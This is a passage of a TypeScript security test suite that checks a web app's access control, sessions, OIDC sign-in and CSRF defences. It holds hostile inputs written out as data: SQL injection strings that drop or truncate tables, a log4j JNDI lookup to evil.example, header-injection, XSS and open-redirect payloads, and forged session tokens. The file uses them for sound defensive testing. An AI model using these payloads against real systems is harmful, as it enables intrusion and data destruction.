import type { QueryResultRow } from 'pg';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import { hashInviteToken, readSession, redactPhones } from '@texttorta/core';
import { seal } from '../../../packages/core/src/auth/sealed';
import { makeTeam, makeUser, withClient, type Team } from '../../../packages/core/test/helpers';
import { generateSlug } from '../lib/slug';
import { GET as agencyGet, PATCH as agencyPatch } from '../app/api/agencies/[agencyId]/route';
import {
  GET as invitesGet,
  POST as invitesPost,
} from '../app/api/agencies/[agencyId]/invites/route';
import { DELETE as inviteDelete } from '../app/api/agencies/[agencyId]/invites/[inviteId]/route';
import {
  DELETE as memberDelete,
  PATCH as memberPatch,
} from '../app/api/agencies/[agencyId]/members/[userId]/route';
import { POST as agenciesPost } from '../app/api/agencies/route';
import { GET as callbackGet } from '../app/api/auth/callback/route';
import { GET as loginGet } from '../app/api/auth/login/route';
import { POST as logoutPost } from '../app/api/auth/logout/route';
import { POST as acceptPost } from '../app/api/invites/accept/route';
import { GET as meGet } from '../app/api/me/route';
import {
  call,
  cookiePair,
  errorOf,
  startHarness,
  type ApiHarness,
  type CallResult,
} from './harness';

/**
 * Release security audit (phase 3): negative tests that attack the real route handlers against a real
 * database. Every test asserts the SECURE behaviour. Where the attack currently succeeds the test is marked
 * `it.fails` and names the finding (SEC-nn) of the audit report, so the suite stays green while the defect is
 * on record; when the defect is fixed the marker must be removed.
 */

let h: ApiHarness;
let a: Team;
let b: Team;

beforeAll(async () => {
  h = await startHarness({ idp: true });
  a = await makeTeam(h.db, h.t.ownerUrl, 'sec-a');
  b = await makeTeam(h.db, h.t.ownerUrl, 'sec-b');
});

afterAll(async () => {
  await h.close();
});

const cookie = (u: { userId: string }): string => h.cookieFor(u.userId);

const owner = <R extends QueryResultRow = QueryResultRow>(sql: string, values: unknown[] = []) =>
  withClient(h.t.ownerUrl, (c) => c.query<R>(sql, values));

const membership = async (agencyId: string, userId: string): Promise<string | undefined> =>
  (
    await owner<{ role: string; status: string }>(
      'select role, status from memberships where agency_id = $1 and user_id = $2',
      [agencyId, userId],
    )
  ).rows.map((r) => `${r.role}/${r.status}`)[0];

const inviteCount = async (agencyId: string): Promise<number> =>
  (await owner('select 1 from invites where agency_id = $1', [agencyId])).rowCount ?? 0;

async function invite(
  team: Team,
  by: { userId: string },
  email: string,
  role = 'agent',
): Promise<{ id: string; token: string; res: CallResult }> {
  const res = await call(invitesPost, `/api/agencies/${team.agencyId}/invites`, {
    method: 'POST',
    cookie: cookie(by),
    params: { agencyId: team.agencyId },
    body: { email, role },
  });
  expect(res.status, res.text).toBe(201);
  const body = res.json as { invite: { id: string }; inviteUrl: string };
  return { id: body.invite.id, token: body.inviteUrl.split('/invite/')[1] as string, res };
}

const accept = (userId: string, token: unknown): Promise<CallResult> =>
  call(acceptPost, '/api/invites/accept', {
    method: 'POST',
    cookie: h.cookieFor(userId),
    body: { token },
  });

const me = (cookieHeader: string): Promise<CallResult> =>
  call(meGet, '/api/me', { cookie: cookieHeader });

describe('3.4 BOLA: an object id of another agency under the caller’s own agency path', () => {
  it('a manager of A cannot revoke an invite of B, and cannot tell it from an id that does not exist', async () => {
    const victim = await invite(b, b.owner, 'bola.victim@example.com');
    const unknownId = '00000000-0000-4000-8000-00000000dead';
    const del = (inviteId: string, as: { userId: string }) =>
      call(inviteDelete, `/api/agencies/${a.agencyId}/invites/${inviteId}`, {
        method: 'DELETE',
        cookie: cookie(as),
        params: { agencyId: a.agencyId, inviteId },
      });
    for (const actor of [a.owner, a.admin]) {
      const foreign = await del(victim.id, actor);
      const missing = await del(unknownId, actor);
      expect([foreign.status, errorOf(foreign).code]).toEqual([404, 'not_found']);
      expect(foreign.text).toBe(missing.text);
    }
    expect((await del(victim.id, a.agent)).status).toBe(403);
    const row = await owner<{ revoked_at: Date | null }>(
      'select revoked_at from invites where id = $1',
      [victim.id],
    );
    expect(row.rows[0]?.revoked_at).toBeNull();
  });

  it('a manager of A cannot change the role of, or remove, a member of B', async () => {
    const target = b.agent.userId;
    const path = `/api/agencies/${a.agencyId}/members/${target}`;
    const params = { agencyId: a.agencyId, userId: target };
    for (const actor of [a.owner, a.admin]) {
      const patch = await call(memberPatch, path, {
        method: 'PATCH',
        cookie: cookie(actor),
        params,
        body: { role: 'owner' },
      });
      // An admin is refused for asking for `owner` at all; the owner is told there is no such member.
      expect([403, 404]).toContain(patch.status);
      const del = await call(memberDelete, path, {
        method: 'DELETE',
        cookie: cookie(actor),
        params,
      });
      expect([del.status, errorOf(del).code]).toEqual([404, 'not_found']);
    }
    expect(await membership(b.agencyId, target)).toBe('agent/active');
    expect(await membership(a.agencyId, target)).toBeUndefined();
  });

  it('no agency-scoped read of B answers a member of A, whatever their role in A', async () => {
    for (const actor of [a.owner, a.admin, a.agent]) {
      for (const [handler, path] of [
        [agencyGet, `/api/agencies/${b.agencyId}`],
        [invitesGet, `/api/agencies/${b.agencyId}/invites`],
      ] as const) {
        const res = await call(handler, path, {
          cookie: cookie(actor),
          params: { agencyId: b.agencyId },
        });
        expect([res.status, errorOf(res).code], path).toEqual([403, 'forbidden']);
        expect(res.text).not.toContain('Agency sec-b');
      }
    }
  });
});

describe('3.4 mass assignment and parameter pollution', () => {
  it('server-owned invite fields in the body are refused and create nothing', async () => {
    const before = await inviteCount(a.agencyId);
    for (const extra of [
      { agencyId: b.agencyId },
      { agency_id: b.agencyId },
      { invitedBy: b.owner.userId },
      { expiresAt: '2099-01-01T00:00:00Z' },
      { ttlDays: 3650 },
      { tokenHash: 'aa'.repeat(32) },
      { token: 'A'.repeat(43) },
      { id: '00000000-0000-4000-8000-000000000001' },
      { acceptedAt: null },
    ]) {
      const res = await call(invitesPost, `/api/agencies/${a.agencyId}/invites`, {
        method: 'POST',
        cookie: cookie(a.owner),
        params: { agencyId: a.agencyId },
        body: { email: 'mass.assign@example.com', role: 'agent', ...extra },
      });
      expect([res.status, errorOf(res).code], JSON.stringify(extra)).toEqual([
        400,
        'invalid_input',
      ]);
    }
    expect(await inviteCount(a.agencyId)).toBe(before);
  });

  it('a __proto__ or constructor key never raises the role and never pollutes Object.prototype', async () => {
    const before = await inviteCount(a.agencyId);
    for (const rawBody of [
      '{"email":"proto.one@example.com","role":"agent","__proto__":{"role":"owner"}}',
      '{"email":"proto.two@example.com","role":"agent","constructor":{"prototype":{"role":"owner"}}}',
    ]) {
      const res = await call(invitesPost, `/api/agencies/${a.agencyId}/invites`, {
        method: 'POST',
        cookie: cookie(a.admin),
        params: { agencyId: a.agencyId },
        rawBody,
      });
      if (res.status === 201) {
        expect((res.json as { invite: { role: string } }).invite.role).toBe('agent');
      } else {
        expect(res.status).toBe(400);
      }
    }
    expect(({} as Record<string, unknown>).role).toBeUndefined();
    const owners = await owner(
      "select 1 from invites where agency_id = $1 and role = 'owner' and email like 'proto.%'",
      [a.agencyId],
    );
    expect(owners.rowCount).toBe(0);
    expect(await inviteCount(a.agencyId)).toBeLessThanOrEqual(before + 2);
  });

  it('a duplicated JSON key cannot smuggle `owner` past an admin', async () => {
    const res = await call(invitesPost, `/api/agencies/${a.agencyId}/invites`, {
      method: 'POST',
      cookie: cookie(a.admin),
      params: { agencyId: a.agencyId },
      rawBody: '{"email":"dup.key@example.com","role":"agent","role":"owner"}',
    });
    expect([res.status, errorOf(res).code]).toEqual([403, 'forbidden']);
    const rows = await owner("select 1 from invites where email = 'dup.key@example.com'");
    expect(rows.rowCount).toBe(0);
  });

  it('query-string and header overrides of role, agency and method are ignored', async () => {
    const x = await makeTeam(h.db, h.t.ownerUrl, 'sec-pollute');
    const res = await call(
      memberPatch,
      `/api/agencies/${x.agencyId}/members/${x.agent.userId}?role=owner&agencyId=${b.agencyId}&userId=${x.admin.userId}`,
      {
        method: 'PATCH',
        cookie: cookie(x.admin),
        params: { agencyId: x.agencyId, userId: x.agent.userId },
        body: { role: 'admin' },
        headers: { 'X-HTTP-Method-Override': 'DELETE', 'X-Role': 'owner' },
      },
    );
    expect(res.status).toBe(200);
    expect(await membership(x.agencyId, x.agent.userId)).toBe('admin/active');
    expect(await membership(x.agencyId, x.admin.userId)).toBe('admin/active');

    // A GET that claims to be a PATCH changes nothing.
    const get = await call(agencyGet, `/api/agencies/${x.agencyId}`, {
      cookie: cookie(x.owner),
      params: { agencyId: x.agencyId },
      headers: { 'X-HTTP-Method-Override': 'PATCH', 'X-Method-Override': 'PATCH' },
    });
    expect(get.status).toBe(200);
    expect((get.json as { agency: { name: string } }).agency.name).toBe('Agency sec-pollute');
  });

  it.each([
    ['an array', ['owner']],
    ['an object', { value: 'owner' }],
    ['upper case', 'OWNER'],
    ['padded', ' owner'],
    ['an unknown role', 'superadmin'],
    ['a number', 0],
    ['null', null],
    ['true', true],
  ])('a role sent as %s is a 400 and changes nothing', async (_, role) => {
    const res = await call(memberPatch, `/api/agencies/${a.agencyId}/members/${a.agent.userId}`, {
      method: 'PATCH',
      cookie: cookie(a.owner),
      params: { agencyId: a.agencyId, userId: a.agent.userId },
      body: { role },
    });
    expect([res.status, errorOf(res).code]).toEqual([400, 'invalid_input']);
    expect(await membership(a.agencyId, a.agent.userId)).toBe('agent/active');
  });

  it('a new agency cannot be created with live sending on, a creator or an id of the caller’s choice', async () => {
    const u = await makeUser(h.db, 'sec-live');
    for (const extra of [
      { liveSendingEnabled: true },
      { live_sending_enabled: true },
      { createdBy: a.owner.userId },
      { id: a.agencyId },
      { role: 'owner', userId: a.owner.userId },
    ]) {
      const res = await call(agenciesPost, '/api/agencies', {
        method: 'POST',
        cookie: cookie(u),
        body: { name: 'Mass Assigned', ...extra },
      });
      expect(res.status, JSON.stringify(extra)).toBe(400);
    }
    const rows = await owner(
      "select 1 from agencies where name = 'Mass Assigned' or live_sending_enabled",
    );
    expect(rows.rowCount).toBe(0);
  });

  it('accepting an invite takes nothing but the token: no user, role or agency of the caller’s choice', async () => {
    const invitee = await makeUser(h.db, 'sec-accept');
    const created = await invite(a, a.owner, invitee.email, 'agent');
    for (const extra of [{ role: 'owner' }, { userId: a.owner.userId }, { agencyId: b.agencyId }]) {
      const res = await call(acceptPost, '/api/invites/accept', {
        method: 'POST',
        cookie: cookie(invitee),
        body: { token: created.token, ...extra },
      });
      expect(res.status, JSON.stringify(extra)).toBe(400);
    }
    expect(await membership(a.agencyId, invitee.userId)).toBeUndefined();
    expect((await accept(invitee.userId, created.token)).status).toBe(200);
    expect(await membership(a.agencyId, invitee.userId)).toBe('agent/active');
    expect(await membership(b.agencyId, invitee.userId)).toBeUndefined();
  });
});

describe('3.15 invite tokens: guessing, near misses, replay and leakage', () => {
  it('near misses, the stored hash and the invite id are not the token, and do not burn it', async () => {
    const invitee = await makeUser(h.db, 'sec-near');
    const created = await invite(a, a.owner, invitee.email);
    const t = created.token;
    const hash = hashInviteToken(t);
    const guesses: string[] = [
      t.slice(0, -1),
      t.slice(1),
      `${t}A`,
      `${t} `,
      ` ${t}`,
      `${t}\n`,
      t.toUpperCase(),
      t.toLowerCase(),
      encodeURIComponent(`${t}=`),
      `${t}=`,
      `${t}%00`,
      hash.toString('hex'),
      hash.toString('base64url'),
      hash.toString('base64'),
      created.id,
      `../${t}`,
      t.split('').reverse().join(''),
    ];
    for (const guess of guesses.filter((g) => g !== t)) {
      const res = await accept(invitee.userId, guess);
      expect([res.status, errorOf(res).code], String(guess)).toEqual([404, 'invite_not_found']);
      expect(res.setCookies).toEqual([]);
    }
    for (const notAString of [null, 42, true, [t], { token: t }]) {
      expect((await accept(invitee.userId, notAString)).status).toBe(400);
    }
    expect(await membership(a.agencyId, invitee.userId)).toBeUndefined();
    // The real token still works afterwards: the wrong guesses did not consume or lock it.
    expect((await accept(invitee.userId, t)).status).toBe(200);
  });

  it('a revoked token stays dead after the same address is invited again, and after the new one is used', async () => {
    const invitee = await makeUser(h.db, 'sec-replay');
    const first = await invite(a, a.owner, invitee.email, 'admin');
    // Re-inviting replaces (revokes) the first invite.
    const second = await invite(a, a.owner, invitee.email, 'agent');
    const old = await accept(invitee.userId, first.token);
    expect([old.status, errorOf(old).code]).toEqual([409, 'invite_revoked']);
    expect(await membership(a.agencyId, invitee.userId)).toBeUndefined();

    expect((await accept(invitee.userId, second.token)).status).toBe(200);
    expect(await membership(a.agencyId, invitee.userId)).toBe('agent/active');
    // Neither token raises the role now, for the member or for anyone else.
    for (const token of [first.token, second.token]) {
      for (const user of [invitee, a.agent, b.owner]) {
        expect((await accept(user.userId, token)).status).toBe(409);
      }
    }
    expect(await membership(a.agencyId, invitee.userId)).toBe('agent/active');
  });

  it('an expired token cannot be revived by the invitee, and a removed member cannot reuse an old one', async () => {
    const invitee = await makeUser(h.db, 'sec-expired');
    const created = await invite(a, a.owner, invitee.email);
    await owner("update invites set expires_at = now() - interval '1 second' where id = $1", [
      created.id,
    ]);
    const late = await accept(invitee.userId, created.token);
    expect([late.status, errorOf(late).code]).toEqual([409, 'invite_expired']);

    const joiner = await makeUser(h.db, 'sec-rejoin');
    const used = await invite(a, a.owner, joiner.email);
    expect((await accept(joiner.userId, used.token)).status).toBe(200);
    const removed = await call(
      memberDelete,
      `/api/agencies/${a.agencyId}/members/${joiner.userId}`,
      {
        method: 'DELETE',
        cookie: cookie(a.owner),
        params: { agencyId: a.agencyId, userId: joiner.userId },
      },
    );
    expect(removed.status).toBe(204);
    const again = await accept(joiner.userId, used.token);
    expect([again.status, errorOf(again).code]).toEqual([409, 'invite_already_accepted']);
    expect(await membership(a.agencyId, joiner.userId)).toBe('agent/removed');
  });

  it('the token and its hash appear in no log line, header or later response', async () => {
    const invitee = await makeUser(h.db, 'sec-leak');
    const start = h.logs.length;
    const created = await invite(a, a.owner, invitee.email);
    expect(created.res.headers.get('cache-control')).toBe('no-store');
    const wrong = await accept(a.agent.userId, created.token); // email mismatch: a refusal is logged
    expect(wrong.status).toBe(403);
    const ok = await accept(invitee.userId, created.token);
    expect(ok.status).toBe(200);
    const list = await call(invitesGet, `/api/agencies/${a.agencyId}/invites`, {
      cookie: cookie(a.owner),
      params: { agencyId: a.agencyId },
    });
    const hash = hashInviteToken(created.token);
    const haystack = [
      JSON.stringify(h.logs.slice(start)),
      list.text,
      ok.text,
      wrong.text,
      JSON.stringify([...ok.headers.entries()]),
      JSON.stringify([...created.res.headers.entries()]),
    ].join('\n');
    for (const secret of [created.token, hash.toString('hex'), hash.toString('base64url')]) {
      expect(haystack).not.toContain(secret);
    }
    expect(haystack).not.toContain(invitee.email);
  });

  // SEC-06 (LOW): there is no throttling of wrong invite tokens (nor of sign-in starts or invite-page
  // lookups). A 256-bit token cannot be guessed, so this is defence in depth and abuse control only.
  it.fails('SEC-06: repeated wrong tokens from one session are throttled', async () => {
    const statuses = new Set<number>();
    for (let i = 0; i < 40; i++) {
      statuses.add((await accept(a.agent.userId, `wrong-token-${i}-${'x'.repeat(30)}`)).status);
    }
    expect([...statuses]).toContain(429);
  });
});

describe('3.3 session cookie tampering', () => {
  const now = (): number => Math.floor(Date.now() / 1000);
  const sessionCookie = (value: string): string => `${h.names.session}=${value}`;
  const payload = (over: Record<string, unknown> = {}): Record<string, unknown> => {
    const iat = now();
    return { uid: a.owner.userId, iat, iatMs: iat * 1000, exp: iat + 3600, ...over };
  };

  it('accepts a correctly sealed session (control)', async () => {
    const value = seal(payload(), h.sessionSecret, 'session');
    expect((await me(sessionCookie(value))).status).toBe(200);
  });

  it.each([
    ['sealed for another purpose (the sign-in flow key)', () => payload(), 'oidc-flow'],
    ['a lifetime longer than 8 hours', () => payload({ exp: now() + 30 * 86_400 }), 'session'],
    ['already expired', () => payload({ iat: now() - 7200, exp: now() - 1 }), 'session'],
    ['issued in the future', () => payload({ iat: now() + 3600, exp: now() + 7200 }), 'session'],
    ['a user id that is not a UUID', () => payload({ uid: "' or 1=1 --" }), 'session'],
    [
      'a user that does not exist',
      () => payload({ uid: '00000000-0000-4000-8000-00000000beef' }),
      'session',
    ],
    [
      'string timestamps',
      () => payload({ iat: String(now()), exp: String(now() + 60) }),
      'session',
    ],
    ['fractional timestamps', () => payload({ iat: now() + 0.5, exp: now() + 60.5 }), 'session'],
    ['no expiry', () => payload({ exp: undefined }), 'session'],
    ['role and agency claims but no uid', () => ({ role: 'owner', agencyId: 'x' }), 'session'],
  ])('refuses a value sealed with the real secret but %s', async (_, make, purpose) => {
    const value = seal(make(), h.sessionSecret, purpose);
    const res = await me(sessionCookie(value));
    expect([res.status, errorOf(res).code]).toEqual([401, 'unauthenticated']);
  });

  it('extra claims in a validly sealed session grant nothing: role and agency come from the database', async () => {
    const value = seal(
      {
        ...payload({ uid: a.agent.userId }),
        role: 'owner',
        agencyId: b.agencyId,
        memberships: [{ agencyId: b.agencyId, role: 'owner' }],
      },
      h.sessionSecret,
      'session',
    );
    const who = await me(sessionCookie(value));
    expect(who.status).toBe(200);
    expect((who.json as { memberships: { agencyId: string; role: string }[] }).memberships).toEqual(
      [{ agencyId: a.agencyId, agencyName: 'Agency sec-a', role: 'agent' }],
    );
    const foreign = await call(agencyGet, `/api/agencies/${b.agencyId}`, {
      cookie: sessionCookie(value),
      params: { agencyId: b.agencyId },
    });
    expect(foreign.status).toBe(403);
    const rename = await call(agencyPatch, `/api/agencies/${a.agencyId}`, {
      method: 'PATCH',
      cookie: sessionCookie(value),
      params: { agencyId: a.agencyId },
      body: { name: 'Pwned' },
    });
    expect(rename.status).toBe(403);
  });

  it('refuses every single-character change, truncation, re-encoding and part swap of a real session', async () => {
    const good = seal(payload(), h.sessionSecret, 'session');
    const other = seal(payload({ uid: a.agent.userId }), h.sessionSecret, 'session');
    const [v, iv, body, tag] = good.split('.') as [string, string, string, string];
    const [, iv2, body2, tag2] = other.split('.') as [string, string, string, string];
    const flip = (s: string, i: number): string =>
      `${s.slice(0, i)}${s[i] === 'A' ? 'B' : 'A'}${s.slice(i + 1)}`;
    const forged = [
      [v, flip(iv, 0), body, tag],
      [v, iv, flip(body, 0), tag],
      [v, iv, flip(body, body.length - 2), tag],
      [v, iv, body, flip(tag, 0)],
      [v, iv, body, ''],
      [v, iv, body, tag.slice(0, 8)],
      [v, iv, body],
      ['v0', iv, body, tag],
      ['none', iv, body, tag],
      [v, iv2, body, tag],
      [v, iv, body2, tag],
      [v, iv, body, tag2],
      [v, iv2, body2, tag],
      [v, iv, `${body}=`, tag],
      [v, iv, body, `${tag}==`],
      [v, iv, Buffer.from(JSON.stringify(payload())).toString('base64url'), tag],
      [v, '', Buffer.from(JSON.stringify(payload())).toString('base64url'), ''],
    ].map((parts) => parts.join('.'));
    forged.push(good.toUpperCase(), `${good}.`, `.${good}`, `${good}.${tag}`);
    forged.push(Buffer.from(JSON.stringify(payload())).toString('base64url'));
    // An unsigned JWT in the style of `alg: none`.
    forged.push(
      `${Buffer.from('{"alg":"none","typ":"JWT"}').toString('base64url')}.${Buffer.from(
        JSON.stringify({ sub: a.owner.userId, uid: a.owner.userId, exp: now() + 3600 }),
      ).toString('base64url')}.`,
    );
    for (const value of forged) {
      expect((await me(sessionCookie(value))).status, value.slice(0, 40)).toBe(401);
    }
    expect((await me(sessionCookie(good))).status).toBe(200);
  });

  it('session fixation: a session planted before sign-in is replaced and never becomes the victim’s', async () => {
    const attacker = {
      sub: 'sec-fix-attacker',
      email: 'fix.attacker@example.com',
      emailVerified: true,
    };
    const victim = { sub: 'sec-fix-victim', email: 'fix.victim@example.com', emailVerified: true };
    const planted = (await h.signIn(attacker)).cookie;
    const plantedSession = planted.split('; ').find((c) => c.startsWith(`${h.names.session}=`));
    expect(plantedSession).toBeDefined();

    // The victim signs in on a browser that already holds the attacker's session cookie.
    const signedIn = await h.signIn(victim, { cookies: plantedSession as string });
    const issued = signedIn.callback.setCookies.find((c) => c.startsWith(`${h.names.session}=`));
    expect(issued).toBeDefined();
    expect(cookiePair(issued as string)).not.toBe(plantedSession);
    expect(issued).toMatch(/; HttpOnly/);
    expect(issued).toMatch(/; SameSite=Lax/);
    const asVictim = await me(cookiePair(issued as string));
    expect((asVictim.json as { user: { email: string } }).user.email).toBe(victim.email);
    // The planted cookie is still only the attacker: it did not turn into the victim's session.
    const asPlanted = await me(plantedSession as string);
    expect((asPlanted.json as { user: { email: string } }).user.email).toBe(attacker.email);
  });
});

describe('3.3 OpenID Connect callback: state, nonce, code and flow binding', () => {
  const victim = { sub: 'sec-oidc-victim', email: 'oidc.victim@example.com', emailVerified: true };

  async function begin(returnTo?: string): Promise<{ flow: string; state: string; nonce: string }> {
    const query = returnTo === undefined ? '' : `?returnTo=${encodeURIComponent(returnTo)}`;
    const login = await call(loginGet, `/api/auth/login${query}`);
    expect(login.status).toBe(302);
    const flowSet = login.setCookies.find((c) => c.startsWith(`${h.names.flow}=`));
    const authorize = new URL(login.headers.get('location') as string);
    expect(authorize.searchParams.get('code_challenge_method')).toBe('S256');
    expect(authorize.searchParams.get('code_challenge')).toMatch(/^[A-Za-z0-9_-]{43}$/);
    expect(authorize.searchParams.get('response_type')).toBe('code');
    return {
      flow: cookiePair(flowSet as string),
      state: authorize.searchParams.get('state') as string,
      nonce: authorize.searchParams.get('nonce') as string,
    };
  }

  const callback = (query: string, cookieHeader?: string): Promise<CallResult> =>
    call(callbackGet, `/api/auth/callback?${query}`, { cookie: cookieHeader });

  const refused = (res: CallResult, error: string): void => {
    expect(res.status).toBe(302);
    expect(res.headers.get('location')).toBe(`/?error=${error}`);
    expect(res.setCookies.some((c) => c.startsWith(`${h.names.session}=`))).toBe(false);
  };

  const tokenCalls = (): number =>
    (h.idp?.requests ?? []).filter((u) => u.endsWith('/oauth2/token')).length;

  it('completes with the right state, nonce and flow cookie (control)', async () => {
    const f = await begin('/team');
    const code = h.idp?.mint(victim, f.nonce) as string;
    const res = await callback(`code=${code}&state=${encodeURIComponent(f.state)}`, f.flow);
    expect(res.status).toBe(302);
    expect(res.headers.get('location')).toBe('/team');
    expect(res.setCookies.some((c) => c.startsWith(`${h.names.session}=v1.`))).toBe(true);
  });

  it('a wrong, missing, empty or duplicated state is refused before the code is ever redeemed', async () => {
    const f = await begin();
    const code = h.idp?.mint(victim, f.nonce) as string;
    const before = tokenCalls();
    for (const query of [
      `code=${code}&state=wrong`,
      `code=${code}`,
      `code=${code}&state=`,
      `code=${code}&state=${encodeURIComponent(f.state)}x`,
      `code=${code}&state=${encodeURIComponent(f.state.slice(0, -1))}`,
      `code=${code}&state=wrong&state=${encodeURIComponent(f.state)}`,
      `state=${encodeURIComponent(f.state)}`,
      `code=&state=${encodeURIComponent(f.state)}`,
      `code=${'c'.repeat(2049)}&state=${encodeURIComponent(f.state)}`,
    ]) {
      refused(await callback(query, f.flow), 'signin_failed');
    }
    expect(tokenCalls()).toBe(before);
  });

  it('login CSRF: the attacker’s code and state do not complete in a browser holding another flow', async () => {
    const attackerFlow = await begin();
    const victimFlow = await begin();
    const attackerCode = h.idp?.mint(
      { sub: 'sec-oidc-attacker', email: 'oidc.attacker@example.com', emailVerified: true },
      attackerFlow.nonce,
    ) as string;
    // The victim's browser (its own flow cookie) is sent to the callback with the attacker's parameters.
    refused(
      await callback(
        `code=${attackerCode}&state=${encodeURIComponent(attackerFlow.state)}`,
        victimFlow.flow,
      ),
      'signin_failed',
    );
    // And with no flow cookie at all (a browser that never started a sign-in).
    refused(
      await callback(`code=${attackerCode}&state=${encodeURIComponent(attackerFlow.state)}`),
      'signin_expired',
    );
  });

  it('an ID token minted for another nonce (a replayed or injected token) is refused', async () => {
    const f = await begin();
    const other = await begin();
    const code = h.idp?.mint(victim, other.nonce) as string;
    refused(
      await callback(`code=${code}&state=${encodeURIComponent(f.state)}`, f.flow),
      'signin_failed',
    );
    const empty = h.idp?.mint(victim, '') as string;
    refused(
      await callback(`code=${empty}&state=${encodeURIComponent(f.state)}`, f.flow),
      'signin_failed',
    );
  });

  it('a forged or session-purpose value in the flow cookie is refused', async () => {
    const f = await begin();
    const code = h.idp?.mint(victim, f.nonce) as string;
    const iat = Math.floor(Date.now() / 1000);
    const asSession = seal(
      { state: f.state, nonce: f.nonce, codeVerifier: 'v', returnTo: '/', exp: iat + 600 },
      h.sessionSecret,
      'session',
    );
    const expired = seal(
      { state: f.state, nonce: f.nonce, codeVerifier: 'v', returnTo: '/', exp: iat - 1 },
      h.sessionSecret,
      'oidc-flow',
    );
    for (const value of [asSession, expired, 'v1.a.b.c', '']) {
      refused(
        await callback(
          `code=${code}&state=${encodeURIComponent(f.state)}`,
          `${h.names.flow}=${value}`,
        ),
        'signin_expired',
      );
    }
  });

  it('nothing from the provider’s error redirect is reflected', async () => {
    const f = await begin();
    const res = await callback(
      'error=%3Cscript%3Ealert(1)%3C%2Fscript%3E&error_description=%0d%0aSet-Cookie:%20x=1&state=x',
      f.flow,
    );
    refused(res, 'signin_failed');
    expect(JSON.stringify([...res.headers.entries()])).not.toMatch(/script|x=1/);
    expect(res.text).toBe('');
  });

  it.each([
    'https://evil.example/',
    '//evil.example/',
    '///evil.example/',
    '/\\evil.example/',
    '\\\\evil.example/',
    '/\t/evil.example/',
    '/\n/evil.example/',
    '/.//evil.example/',
    '/..//evil.example/',
    '/team/..//evil.example/',
    '/%2e%2e//evil.example',
    'http:evil.example',
    'javascript:alert(1)',
    'data:text/html,<script>alert(1)</script>',
    ' //evil.example',
    '/\u0000/evil.example',
    '@evil.example',
    'evil.example',
    '?next=//evil.example',
    `/${'a'.repeat(600)}`,
    '/team\r\nSet-Cookie: tt_session=x',
    '/team\r\nLocation: https://evil.example',
  ])(
    'open redirect and header injection: returnTo=%j lands on this origin only',
    async (returnTo) => {
      const f = await begin(returnTo);
      const code = h.idp?.mint(victim, f.nonce) as string;
      const res = await callback(`code=${code}&state=${encodeURIComponent(f.state)}`, f.flow);
      expect(res.status).toBe(302);
      const location = res.headers.get('location') as string;
      expect(location.startsWith('/')).toBe(true);
      expect(location.startsWith('//')).toBe(false);
      expect(location).not.toMatch(/[\\\r\n\t\0]/);
      expect(new URL(location, h.baseUrl).origin).toBe(h.baseUrl);
      expect(new URL(location, 'https://app.example.test').host).toBe('app.example.test');
      // Exactly the three cookies of a sign-in: nothing was injected as a header.
      expect(res.setCookies).toHaveLength(3);
      expect(res.headers.get('set-cookie')).not.toContain('tt_session=x');
    },
  );
});

describe('3.11 CSRF: variants beyond a plain foreign Origin', () => {
  it.each([
    ['userinfo that looks like the app', 'http://127.0.0.1:3100@evil.example'],
    ['the app as a subdomain label', 'http://127.0.0.1:3100.evil.example'],
    ['two origins', 'http://127.0.0.1:3100, https://evil.example'],
    ['a path-only value', '/team'],
    ['a sandboxed frame (null)', 'null'],
    ['a file origin', 'file://'],
    ['a browser extension', 'chrome-extension://abcdefghijklmnop'],
    ['localhost instead of 127.0.0.1', 'http://localhost:3100'],
    ['the default port', 'http://127.0.0.1'],
  ])('refuses %s on every kind of state change, including sign-out', async (_, origin) => {
    const x = a;
    const attempts: [unknown, string, string, Record<string, string>, unknown][] = [
      [
        agencyPatch,
        'PATCH',
        `/api/agencies/${x.agencyId}`,
        { agencyId: x.agencyId },
        { name: 'Pwned' },
      ],
      [
        memberDelete,
        'DELETE',
        `/api/agencies/${x.agencyId}/members/${x.agent.userId}`,
        { agencyId: x.agencyId, userId: x.agent.userId },
        undefined,
      ],
      [
        invitesPost,
        'POST',
        `/api/agencies/${x.agencyId}/invites`,
        { agencyId: x.agencyId },
        { email: 'csrf@example.com', role: 'owner' },
      ],
      [logoutPost, 'POST', '/api/auth/logout', {}, undefined],
    ];
    const session = cookie(x.owner);
    for (const [handler, method, path, params, body] of attempts) {
      const res = await call(handler, path, { method, cookie: session, params, body, origin });
      expect([res.status, errorOf(res).code], `${method} ${path}`).toEqual([403, 'csrf_rejected']);
      expect(res.setCookies).toEqual([]);
    }
    expect(await membership(x.agencyId, x.agent.userId)).toBe('agent/active');
    expect((await me(session)).status).toBe(200); // the session was not revoked by the forged sign-out
    const rows = await owner("select 1 from invites where email = 'csrf@example.com'");
    expect(rows.rowCount).toBe(0);
  });

  it('a cross-site "simple" form post (text/plain or urlencoded JSON look-alike) is never parsed as JSON', async () => {
    for (const contentType of [
      'text/plain',
      'application/x-www-form-urlencoded',
      'multipart/form-data; boundary=x',
      'application/jsonp',
      'text/json',
      'application/json-patch+json',
    ]) {
      const res = await call(agencyPatch, `/api/agencies/${a.agencyId}`, {
        method: 'PATCH',
        cookie: cookie(a.owner),
        params: { agencyId: a.agencyId },
        rawBody: '{"name":"Pwned"}',
        contentType,
      });
      expect([res.status, errorOf(res).code], contentType).toEqual([415, 'unsupported_media_type']);
    }
    const name = await owner<{ name: string }>('select name from agencies where id = $1', [
      a.agencyId,
    ]);
    expect(name.rows[0]?.name).toBe('Agency sec-a');
  });

  it('no API response carries CORS headers, even for a request that names a foreign Origin', async () => {
    const res = await call(meGet, '/api/me', {
      cookie: cookie(a.owner),
      origin: 'https://evil.example',
    });
    expect(res.status).toBe(200);
    for (const name of [...res.headers.keys()]) {
      expect(name.toLowerCase().startsWith('access-control-')).toBe(false);
    }
  });
});

describe('3.1 injection: SQL, header and path payloads', () => {
  const SQLI = [
    "'; DROP TABLE agencies; --",
    "' OR '1'='1",
    '1; SELECT pg_sleep(5)',
    '$1; DELETE FROM memberships',
    "\\'; TRUNCATE users CASCADE; --",
    "\"; UPDATE memberships SET role = 'owner' --",
    '${jndi:ldap://evil.example/a}',
    '{{7*7}}',
    '<script>alert(1)</script>',
  ];

  it('an agency name holding SQL is stored and returned verbatim, and nothing else changes', async () => {
    const u = await makeUser(h.db, 'sec-sqli');
    const members = (await owner('select 1 from memberships')).rowCount;
    for (const name of SQLI.slice(0, 5)) {
      const created = await call(agenciesPost, '/api/agencies', {
        method: 'POST',
        cookie: cookie(u),
        body: { name },
      });
      expect(created.status, name).toBe(201);
      const { agencyId } = created.json as { agencyId: string };
